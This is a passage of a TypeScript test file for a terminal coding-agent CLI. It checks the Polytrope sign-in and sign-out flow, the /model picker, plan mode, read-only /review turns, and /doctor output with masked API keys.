  expect(store.get().picker).toBeNull()
  expect(JSON.stringify(store.get().items)).not.toContain(CODE)
  await store.quit()
  expect(await allText(join(session.dir, '..'))).not.toContain(CODE)
})

const GATEWAY_MODEL = 'polytrope/anthropic/claude-haiku-5.5'
/** No key here: only a polytrope model can be built, once signed in. */
const keyless = (send: Send) => (model: string) => {
  if (model.startsWith('polytrope/')) return send
  throw new Error(
    'ANTHROPIC_API_KEY is not set. /login signs in to Polytrope instead, or set the key and start again.',
  )
}

test("/login's second row, where no key runs, says how to use a key instead, and signs nothing in", async () => {
  const { account, seen } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, {
    account,
    sendFor: keyless(scripted([]).send),
  })
  store.submit('/login')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker?.rows[1]).toEqual({
    id: 'key',
    label: 'Use your own key',
    detail: 'set ANTHROPIC_API_KEY and start again',
  })
  store.pick('key')
  expect(await lastNotice(store, 1)).toBe(
    'Set ANTHROPIC_API_KEY and start stellarator again to use your own key.',
  )
  expect(store.get().items.at(-1)).toMatchObject({ kind: 'notice', tone: 'info' })
  expect(seen.saved).toBe(false)
})

test('a sign-in moves a model that cannot run to the gateway model; the sandbox note is told, not ticked', async () => {
  const { account, approve } = fakeAccount()
  const note =
    "The sandbox hides the token from an agent's commands; with --no-sandbox, or for a command you let run outside it, a command can read the token and spend your balance or approve your agents' cards with it: run stellarator logout when you are not using it."
  const { store, session } = await makeStore(scripted([]).send, {
    account: {
      ...account,
      async login(o) {
        const exit = await account.login(o)
        o.say(`${note}\n`)
        return exit
      },
    },
    sendFor: keyless(scripted([]).send),
  })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 3)).toBe(`Now using ${GATEWAY_MODEL}.`)
  const notices = store.get().items.filter((i) => i.kind === 'notice')
  expect(notices.map((i) => [i.tone, i.text])).toEqual([
    ['ok', 'Signed in to Polytrope as ada-laptop. The token is in the keychain.'],
    ['info', note],
    ['ok', `Now using ${GATEWAY_MODEL}.`],
  ])
  expect(store.get().status.model).toBe(GATEWAY_MODEL)
  expect(session.model).toBe(GATEWAY_MODEL)
})

test('a sign-in leaves a model that can run as it is', async () => {
  const { account, approve } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 1)).toBe(
    'Signed in to Polytrope as ada-laptop. The token is in the keychain.',
  )
  await waitFor(store, (s) => s.picker === null)
  await new Promise((resolve) => setTimeout(resolve, 50))
  expect(store.get().items.filter((i) => i.kind === 'notice')).toHaveLength(1)
  expect(store.get().status.model).toBe('anthropic/claude-haiku-5-5')
})

test("/model's Polytrope row, not signed in, starts the sign-in", async () => {
  const { account, approve } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, {
    account,
    sendFor: keyless(scripted([]).send),
    accountModels: async () => null,
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker?.kind === 'model')
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  expect(await lastNotice(store, 2)).toBe(`Now using ${GATEWAY_MODEL}.`)
})

test('esc on the code cancels the sign-in at once, and leaving cancels it too', async () => {
  const { account, seen } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  store.pick(null)
  expect(seen.aborted).toBe(true)
  expect(await lastNotice(store, 1)).toBe('Sign-in cancelled.')
  store.submit('/login')
  await waitFor(store, (s) => s.picker?.kind === 'login' && !s.picker.title.includes(CODE))
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  seen.aborted = false
  await store.quit()
  expect(seen.aborted).toBe(true)
})

test('esc or leaving before the code arrives cancels the sign-in at once, and nothing is saved', async () => {
  for (const how of ['esc', 'quit'] as const) {
    const { account, seen } = fakeAccount({ slowCode: true })
    const { store } = await makeStore(scripted([]).send, { account })
    store.submit('/login')
    await waitFor(store, (s) => s.picker)
    store.pick('polytrope')
    const getting = await waitFor(store, (s) => s.picker)
    expect(getting.title).toBe('Signing in to Polytrope · esc cancels')
    if (how === 'esc') {
      store.pick(null)
      expect(await lastNotice(store, 1)).toBe('Sign-in cancelled.')
    } else await store.quit()
    expect(seen.aborted).toBe(true)
    expect(seen.saved).toBe(false)
  }
})

test('/login and /logout wait while the agent works, so a running turn keeps the token it uses', async () => {
  const { account, seen } = fakeAccount()
  let release = () => {}
  let sent = false
  const send: Send = (request) =>
    new Promise((resolve) => {
      sent = true
      release = () => resolve(scripted([[reply('ok')]]).send(request))
    })
  const { store } = await makeStore(send, { account })
  store.submit('go')
  await waitFor(store, (s) => s.busy)
  store.submit('/login')
  expect(await lastNotice(store, 1)).toBe(
    '/login cannot run while the agent works. Press esc to stop it, then try again.',
  )
  store.submit('/logout')
  expect(await lastNotice(store, 2)).toBe(
    '/logout cannot run while the agent works. Press esc to stop it, then try again.',
  )
  expect(store.get().picker).toBeNull()
  // The turn's call is answered only once it is made.
  await vi.waitFor(() => expect(sent).toBe(true))
  release()
  await waitFor(store, (s) => !s.busy)
  expect(seen.saved).toBe(false)
})

test('the balance is read again after /login and /logout', async () => {
  const { account, approve } = fakeAccount()
  const balance = vi.fn(async () => ({ leftUsd: 1, planPct: null }))
  const { store } = await makeStore(scripted([]).send, {
    account,
    balance,
    model: 'polytrope/anthropic/claude-haiku-5.5',
    sendFor: () => scripted([]).send,
  })
  await waitFor(store, (s) => s.status.balance)
  expect(balance).toHaveBeenCalledTimes(1)
  store.submit('/logout')
  await lastNotice(store, 1)
  await vi.waitFor(() => expect(balance).toHaveBeenCalledTimes(2))
  store.submit('/login')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope')
  await waitFor(store, (s) => s.picker?.title.includes(CODE))
  approve()
  await lastNotice(store, 2)
  await vi.waitFor(() => expect(balance).toHaveBeenCalledTimes(3))
})

test("/logout gives the CLI's lines; one that could not finish needs you", async () => {
  const { account } = fakeAccount()
  const { store } = await makeStore(scripted([]).send, { account })
  store.submit('/logout')
  expect(await lastNotice(store, 1)).toBe('Signed out of Polytrope.')
  const kept: Account = {
    ...account,
    async logout(say) {
      say('The keychain could not be read, so its token was kept and Polytrope was not told.\n')
      return 1
    },
  }
  const { store: other } = await makeStore(scripted([]).send, { account: kept })
  other.submit('/logout')
  await lastNotice(other, 1)
  expect(other.get().items.at(-1)).toMatchObject({ kind: 'notice', tone: 'needsYou' })
})

test("without an account (the demo, or under an agent's command) /login and /logout say so", async () => {
  const { store } = await makeStore(scripted([]).send)
  const line =
    "Signing in to Polytrope is not available here: in the demo, or under an agent's command."
  store.submit('/login')
  expect(await lastNotice(store, 1)).toBe(line)
  store.submit('/logout')
  expect(await lastNotice(store, 2)).toBe(line)
})

const GATEWAY = {
  id: 'anthropic/claude-haiku-5.5',
  name: 'Claude Haiku 5.5',
  pricing: { promptPerMillion: 0.1, completionPerMillion: 0.5 },
}

test("/model groups Polytrope's models, Anthropic's, the one in use, then this folder's recent ones; openai-chat only at the address in use", async () => {
  const { send } = scripted([])
  const { sendFor } = addressed(send)
  // Earlier sessions in this folder: one at the address in use, one at another, one unpriced.
  for (const [model, baseUrl] of [
    ['openai-chat/old-local', LOCAL],
    ['openai-chat/elsewhere', 'https://other.example/v1'],
    ['anthropic/claude-unknown-1', undefined],
  ] as const) {
    const old = await openSession({ home, cwd: work })
    await old.setModel(model, { baseUrl })
    await old.close()
  }
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  const ids = picker.rows.map((r) => r.id)
  expect(ids[0]).toBe('polytrope/anthropic/claude-haiku-5.5')
  expect(ids.slice(1, 1 + KNOWN_MODELS.length)).toEqual(KNOWN_MODELS.map((m) => `anthropic/${m}`))
  expect(ids.slice(1 + KNOWN_MODELS.length)).toEqual([
    'openai-chat/local-model',
    'anthropic/claude-unknown-1',
    'openai-chat/old-local',
  ])
  expect(picker.rows.find((r) => r.id === 'openai-chat/local-model')?.detail).toBe('in use')
  expect(picker.rows.find((r) => r.id === 'openai-chat/old-local')?.detail).toBe('used here before')
})

test('/model says what to set for a provider it cannot reach: Polytrope sign-in, a key, an address', async () => {
  const { send } = scripted([])
  const { store } = await makeStore(send, {
    // As cli.ts: no key for anthropic, no address for openai-chat.
    sendFor: (model, baseUrl) => {
      if (model.startsWith('openai-chat/') && !baseUrl)
        throw new Error('openai-chat needs --base-url.')
      if (model.startsWith('anthropic/'))
        throw new Error(
          'ANTHROPIC_API_KEY is not set. Set it and start again, or pick another model with /model.',
        )
      return send
    },
    // Not signed in.
    accountModels: async () => null,
  })
  store.submit('/model')
  const picker = await waitFor(store, (s) => s.picker)
  expect(picker.rows[0]).toEqual({
    id: 'polytrope',
    label: 'Polytrope',
    detail: 'not signed in: /login signs in, then its models are listed here',
  })
  expect(picker.rows.find((r) => r.id === 'anthropic/claude-fable-5-2')?.detail).toMatch(
    /^ANTHROPIC_API_KEY is not set · \$/,
  )
  expect(picker.rows.at(-1)).toEqual({
    id: 'openai-chat',
    label: 'openai-chat',
    detail: 'start with --model openai-chat/<model> --base-url <address>, and OPENAI_API_KEY set',
  })
  // A row that names no model says what to do, and leaves the model as it is.
  store.pick('polytrope')
  expect(await lastNotice(store, 1)).toBe(
    'Polytrope: not signed in: /login signs in, then its models are listed here.',
  )
  expect(store.get().status.model).toBe('anthropic/claude-haiku-5-5')
})

test('/model to a gateway model mid-session sends no other address to Polytrope, and a turn goes there', async () => {
  const { send, bodies } = scripted([[reply('ok')]])
  const { asked, sendFor } = addressed(send)
  const session = await openSession({ home, cwd: work })
  await session.setModel('openai-chat/local-model', { baseUrl: LOCAL })
  const { store } = await makeStore(send, {
    session,
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    sendFor,
    accountModels: async () => [GATEWAY],
  })
  store.submit('/model')
  await waitFor(store, (s) => s.picker)
  store.pick('polytrope/anthropic/claude-haiku-5.5')
  await waitFor(store, (s) => s.status.model === 'polytrope/anthropic/claude-haiku-5.5')
  expect(session.meta.baseUrl).toBeUndefined()
  await run(store, 'hi')
  expect(asked.at(-1)).toEqual(['polytrope/anthropic/claude-haiku-5.5', undefined])
  expect(bodies[0]?.model).toBe('anthropic/claude-haiku-5.5')
})

const toolNames = (body: Json | undefined) =>
  ((body?.tools ?? []) as { name: string }[]).map((t) => t.name)

test('/plan turns plan mode on and off: the status says it, a turn in it is offered no edit or write, the one after is', async () => {
  const { send, bodies } = scripted([[reply('The plan.')], [reply('Done.')]])
  const { store } = await makeStore(send)
  store.submit('/plan')
  expect(await lastNotice(store, 1)).toBe(
    'Plan mode: the agent investigates and proposes; edit and write are not offered, and with the sandbox off no command runs. /plan again leaves it.',
  )
  expect(store.get().status.plan).toBe(true)
  // Its plain-mode form: /status says it too.
  store.submit('/status')
  await waitFor(store, (s) =>
    s.items.some((i) => i.kind === 'notice' && i.text.includes('· plan mode: read-only')),
  )
  await run(store, 'how would you split the module?')
  expect(toolNames(bodies[0])).not.toContain('edit')
  expect(toolNames(bodies[0])).not.toContain('write')
  expect(JSON.stringify(bodies[0]?.input)).toContain('Plan mode')
  store.submit('/plan')
  expect(await lastNotice(store, 2)).toBe('Plan mode off: the agent may change files again.')
  expect(store.get().status.plan).toBe(false)
  await run(store, 'do it')
  expect(toolNames(bodies[1])).toContain('edit')
  expect(toolNames(bodies[1])).toContain('write')
})

test('plan mode is kept in the session: a restart resumes in it, /fork copies it, /clear keeps it, /resume follows each session', async () => {
  const { send, bodies } = scripted([[reply('first')], [reply('again')], [reply('done')]])
  const { store, session } = await makeStore(send)
  await run(store, 'hello')
  store.submit('/plan')
  await lastNotice(store, 1)
  // A restart, or a crash: the session's folder opened again. Leaving waits for /plan's write.
  await store.quit(true)
  expect(session.meta.plan).toBe(true)
  const { store: again } = await makeStore(send, {
    session: await openSession({ home, cwd: work, resume: session.id }),
  })
  expect(again.get().status.plan).toBe(true)
  await run(again, 'next')
  expect(toolNames(bodies[1])).not.toContain('write')
  again.submit('/fork')
  await waitFor(again, (s) => s.picker)
  again.pick('here')
  const forked = (await lastNotice(again, 1))?.match(/^Forked into session (\S+)\./)?.[1]
  expect(again.get().status.plan).toBe(true)
  // /clear keeps it: the person turned it on for the work in this folder, not for one conversation.
  again.submit('/clear')
  expect(await lastNotice(again, 2)).toBe('New session. The last one is kept: /resume.')
  expect(again.get().status.plan).toBe(true)
  again.submit('/plan')
  expect(await lastNotice(again, 3)).toMatch(/^Plan mode off/)
  await run(again, 'do it')
  expect(toolNames(bodies[2])).toContain('write')
  // /resume follows the session moved to: the fork is in plan mode.
  again.submit('/resume')
  await waitFor(again, (s) => s.picker)
  again.pick(forked ?? '')
  await waitFor(again, (s) => s.status.plan === true)
})

test('/plan while the agent works takes effect from the next turn, and says so', async () => {
  const { send } = scripted([[reply('a')], [reply('b')]])
  const { store } = await makeStore(send)
  store.submit('first')
  await waitFor(store, (s) => s.busy)
  store.submit('/plan')
  expect(await lastNotice(store, 1)).toMatch(/^Plan mode from the next turn: /)
  await waitFor(store, (s) => !s.busy)
})

test('/review runs its turn in plan mode, queued behind a turn too; the turn after it is not', async () => {
  const { send, bodies } = scripted([[reply('a')], [reply('No findings.')], [reply('ok')]])
  const { store } = await makeStore(send)
  await repo()
  store.submit('first')
  await waitFor(store, (s) => s.busy)
  store.submit('/review')
  await waitFor(store, (s) => !s.busy && bodies.length === 2)
  expect(toolNames(bodies[0])).toContain('write')
  expect(toolNames(bodies[1])).not.toContain('write')
  expect(toolNames(bodies[1])).not.toContain('edit')
  expect(JSON.stringify(bodies[1]?.input)).toContain('Change no file.')
  expect(store.get().status.plan).toBeFalsy()
  await run(store, 'thanks')
  expect(toolNames(bodies[2])).toContain('write')
})

test('a queued /review never becomes a steer: the writable turn does not take it, it runs read-only after', async () => {
  let release = () => {}
  const held = new Promise<void>((resolve) => {
    release = resolve
  })
  const { send, bodies } = streamed([
    { output: [call('write', { path: 'a.txt', content: 'a' })], hold: held },
    [reply('ok')],
    [reply('No findings.')],
  ])
  const { store } = await makeStore(send)
  await repo()
  store.submit('go')
  await waitFor(store, (s) => s.busy)
  store.submit('/review')
  await waitFor(store, (s) => s.queue.length === 1)
  expect(store.steerQueued()).toBe(false)
  expect(store.get().queue[0]?.steer).toBe(false)
  release()
  await waitFor(store, (s) => !s.busy && bodies.length === 3)
  expect(JSON.stringify(bodies[1]?.input)).not.toContain('Change no file.')
  expect(JSON.stringify(bodies[2]?.input)).toContain('Change no file.')
  expect(toolNames(bodies[2])).not.toContain('write')
})

test('a queued /review given back, by a stop or by ↑, comes back as the /review it was, to run read-only again', async () => {
  let release = () => {}
  const held = new Promise<void>((resolve) => {
    release = resolve
  })
  const { send } = streamed([
    { output: [reply('one')], hold: held },
    { output: [reply('two')], hold: held },
  ])
  const { store } = await makeStore(send)
  await repo()
  store.submit('first')
  await waitFor(store, (s) => s.streaming !== '')
  store.submit('/review main')
  await waitFor(store, (s) => s.queue.length === 1)
  expect(store.takeQueue()).toEqual([
    expect.objectContaining({ text: '/review main', readOnly: true }),
  ])
  store.submit('/review main')
  await waitFor(store, (s) => s.queue.length === 1)
  store.interrupt()
  await waitFor(store, (s) => !s.busy)
  expect(store.takeDraft()).toBe('/review main')
  release()
})

test('a /review whose turn cannot start goes back to the input as the /review it was', async () => {
  const { store } = await makeStore(streamed([]).send, {
    sendFor: () => {
      throw new Error('ANTHROPIC_API_KEY is not set.')
    },
  })
  await repo()
  store.submit('/review')
  await waitFor(store, (s) => !s.busy && s.draft !== null)
  expect(store.takeDraft()).toBe('/review')
})

test('/doctor prints one line per check, ✓ in the ok tone and ▲ with its fix in the warning tone, from what is in use', async () => {
  const { send } = scripted([])
  const seen: unknown[] = []
  const { store, session } = await makeStore(send, {
    model: 'openai-chat/local-model',
    baseUrl: LOCAL,
    doctor: async (live) => {
      seen.push(live)
      return [
        { ok: true, line: 'Sandbox on (bwrap)' },
        { ok: false, line: 'git is not installed', fix: 'install git' },
      ]
    },
  })
  store.submit('/doctor')
  await waitFor(store, (s) => s.items.filter((i) => i.kind === 'notice').length >= 2)
  const notices = store.get().items.flatMap((i) => (i.kind === 'notice' ? [i] : []))
  expect(notices.map((n) => [n.tone, n.text])).toEqual([
    ['ok', '✓ Sandbox on (bwrap)'],
    ['warn', '▲ git is not installed · fix: install git'],
  ])
  expect(seen).toEqual([
    {
      model: 'openai-chat/local-model',
      baseUrl: LOCAL,
      sandbox: 'off',
      sessions: join(session.dir, '..'),
    },
  ])
})

test('/doctor masks each key in use in its lines, as every notice is', async () => {
  const { store } = await makeStore(scripted([]).send, {
    secrets: () => [SECRET],
    doctor: async () => [{ ok: true, line: `Address: https://proxy.example/${SECRET}/v1` }],
  })
  store.submit('/doctor')
  expect(await lastNotice(store, 1)).toBe('✓ Address: https://proxy.example/****/v1')
})

test('/doctor says so where it cannot run', async () => {
  const { store } = await makeStore(scripted([]).send)
  store.submit('/doctor')
  expect(await lastNotice(store, 1)).toBe('/doctor is not available here.')
})
